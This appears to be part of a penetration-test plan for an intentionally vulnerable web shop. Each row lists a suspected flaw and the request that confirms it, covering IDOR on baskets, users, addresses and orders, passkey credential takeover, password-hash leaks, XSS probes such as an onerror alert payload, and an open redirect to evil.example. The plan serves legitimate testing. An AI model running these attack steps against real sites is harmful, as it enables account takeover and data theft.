| T-068 IDOR / broken object-level authorization — server.ts:640 | Same GET /rest/basket/:id cross-account request as T-050; reuse that result. | - | T-050 |
| T-069 Basket checkout lacks owner check | As account-1, POST /rest/basket/:id/checkout using account-2's basket id; observe whether account-2's basket is consumed and an order recorded despite belonging to account-2. Reuses basket setup from T-050. | account-2 has a basket with items | T-050 |
| T-070 Basket coupon update lacks ownership check on basket id | As account-1, PUT /rest/basket/:id/coupon/:coupon using account-2's basket id and a valid coupon; observe whether account-2's basket coupon field changes. Reuses basket setup from T-050. | account-2 has a basket; a valid coupon code | T-050 |
| T-037 Basket item update not bound to the owning basket — routes/basketItems.ts:68 | As account-1, PUT /api/BasketItems/:id using an item id belonging to account-2; observe whether the quantity of account-2's basket item changes. | account-2 has a basket item | - |
| T-063 IDOR / broken object-level authorization — server.ts:456 | Same PUT /api/BasketItems/:id cross-account request as T-037; reuse that result. | - | T-037 |
| T-060 Basket ownership check bypass — routes/basketItems.ts:37 | As account-1, POST /api/BasketItems with a raw JSON body containing two BasketId keys: the first set to account-1's own basket id, the last set to account-2's; observe whether the item is added to account-2's basket. | account-2 has a basket | - |
| T-133 Basket ownership check and save use different — routes/basketItems.ts:42 | Same duplicate-key POST /api/BasketItems request as T-060; reuse that result. | - | T-060 |
| T-018 Passkey registration overwrites another user's — routes/passkey.ts:142 | As account-1, call passkey login-options with account-2's email to obtain account-2's credentialID, then POST /rest/passkey/register-verify re-registering that credentialID with account-1's own key; attempt login-verify as account-2's credential afterward to see if it authenticates as account-2. | account-2 registered with a passkey | - |
| T-062 Any authenticated user can read any user record by ID — server.ts:395 | As account-1, GET /api/Users/:id with account-2's id; observe whether account-2's user record is returned. | - | - |
| T-074 Any authenticated user can list all user accounts — server.ts:393 | As account-1, GET /api/Users; observe whether the list includes other users' records beyond account-1's own. | - | T-062 |
| T-081 Authentication details exposed to any — routes/authenticatedUsers.ts:12 | As account-1, GET /rest/user/authentication-details; observe whether response includes emails/roles of other accounts including admin-1. | - | - |
| T-082 User list exposed to any authenticated caller — server.ts:638 | Same GET /rest/user/authentication-details request as T-081; reuse that result. | - | T-081 |
| T-076 Any authenticated user can list all complaints — server.ts:411 | As account-1, GET /api/Complaints; observe whether complaints filed by other users (not account-1) appear in the list. | a complaint filed by account-2 | - |
| T-080 Address update route lacks ownership check — server.ts:480 | As account-1, PUT /api/Addresss/:id using an address id belonging to account-2; observe whether account-2's address record is overwritten. | account-2 has an address record | - |
| T-075 Missing authorization on product update and basket item routes | As unauthenticated caller, PUT /api/Products/:id with a changed price; separately as account-1, GET and DELETE /api/BasketItems/:id for an item belonging to account-2; observe whether product changes without auth and whether account-2's item is read/deleted. | existing product id; account-2 has a basket item | - |
| T-077 Product update route lacks authentication and role check — server.ts:538 | Same unauthenticated PUT /api/Products/:id price-change request as T-075; reuse that result. | - | T-075 |
| T-131 Product creation lacks an administrative role check — server.ts:399 | As account-1 (plain customer), POST /api/Products with a crafted name/price/description; observe whether the product is created despite no admin role. | - | - |
| T-116 Unauthenticated memories listing includes user records — routes/memory.ts:24 | As unauthenticated caller, GET /rest/memories; observe whether response includes user records (email, role) belonging to other accounts. | - | - |
| T-115 Whoami endpoint returns arbitrary user fields — routes/currentUser.ts:58 | As account-1, GET /rest/user/whoami?fields=password&callback=x; observe whether the JSONP response exposes the password hash field. | - | - |
| T-123 Full user record embedded in JWT payload — routes/login.ts:24 | As account-1, log in and base64-decode the returned JWT payload; observe whether it contains the full user row including password hash. | - | - |
| T-134 Order history keyed by vowel-masked email — routes/orderHistory.ts:17 | Register account-1 with an email that is a vowel-variant of account-2's email, then call the order-history feature as account-1; observe whether account-2's orders appear. | account-2 with an order; ability to register a vowel-colliding email | - |
| T-119 Order data matched by lossy masked email — routes/dataExport.ts:33 | Using the same vowel-colliding account-1 from T-134, POST /rest/user/data-export; observe whether account-2's orders appear in the export. Reuses T-134 setup. | account-2 with an order; vowel-colliding account-1 | T-134 |
| T-135 Order tracking returns any order by id — routes/trackOrder.ts:18 | As unauthenticated caller, GET /rest/track-order/:id using an order id belonging to account-2; observe whether that order's data is returned. | account-2 has an order id | - |
| T-136 Recycle records are readable by id without an owner check — server.ts:418 | As unauthenticated caller, GET /api/Recycles/:id using a recycle record id belonging to account-2; observe whether that record is returned. | account-2 has a recycle record | - |
| T-137 Application configuration exposed without authentication — server.ts:644 | As unauthenticated caller, GET /rest/admin/application-configuration; observe whether full configuration (minus LLM URL) is returned without login. | - | - |
| T-138 Metrics endpoint exposed without authentication — server.ts:769 | As unauthenticated caller, GET /metrics; observe whether operational and challenge-progress metrics are returned without login. | - | - |
| T-043 DOM XSS from search query parameter — search-result.component.ts:146 | Using the proof browser, open /search?q=&lt;img src=x onerror=alert(1)&gt; as any visitor; observe whether the script executes, confirming innerHTML renders attacker HTML untrusted-sanitized. | proof browser (available) | - |
| T-109 Reflected XSS — track-result.component.ts:49 | Using the proof browser, open /track-result?id=&lt;script marker&gt; as any visitor; observe whether the marker executes in the rendered orderId field. | proof browser (available); marker file/script (available) | - |
| T-001 Stored XSS from content marked trusted and rendered as HTML | As account-1, POST /api/Feedbacks with a comment containing a markup marker, then using the proof browser open the About page as a second visitor; observe whether the marker renders/executes despite server-side sanitization. | proof browser (available) | - |
| T-107 Stored XSS — administration.component.ts:74 | Register account-1 with an email containing a markup marker, then as admin-1 open the administration page in the proof browser; observe whether the marker executes in the admin's view of the user list. | proof browser (available); admin-1 session | - |
| T-108 DOM XSS — data-export.component.ts:72 | As account-1, store a markup marker in a profile/review field, then trigger POST /rest/user/data-export and open the resulting export window in the proof browser; observe whether the marker executes via document.write. | proof browser (available) | - |
| T-099 Unsanitized login IP stored from header — routes/saveLoginIp.ts:32 | As account-1, GET /rest/saveLoginIp with a true-client-ip header containing a markup marker, then view the last-login-ip page in the proof browser as account-1; observe whether the marker executes (challenge flag state unknown). | proof browser (available) | - |
| T-088 Redirect allowlist matched by substring — lib/insecurity.ts:136 | As unauthenticated caller, craft a redirect link with to=https://shop-domain.example?evil.example (embedding an allowlisted string) and open it in the proof browser; observe whether the browser is redirected to the attacker-chosen host. | proof browser (available) | - |
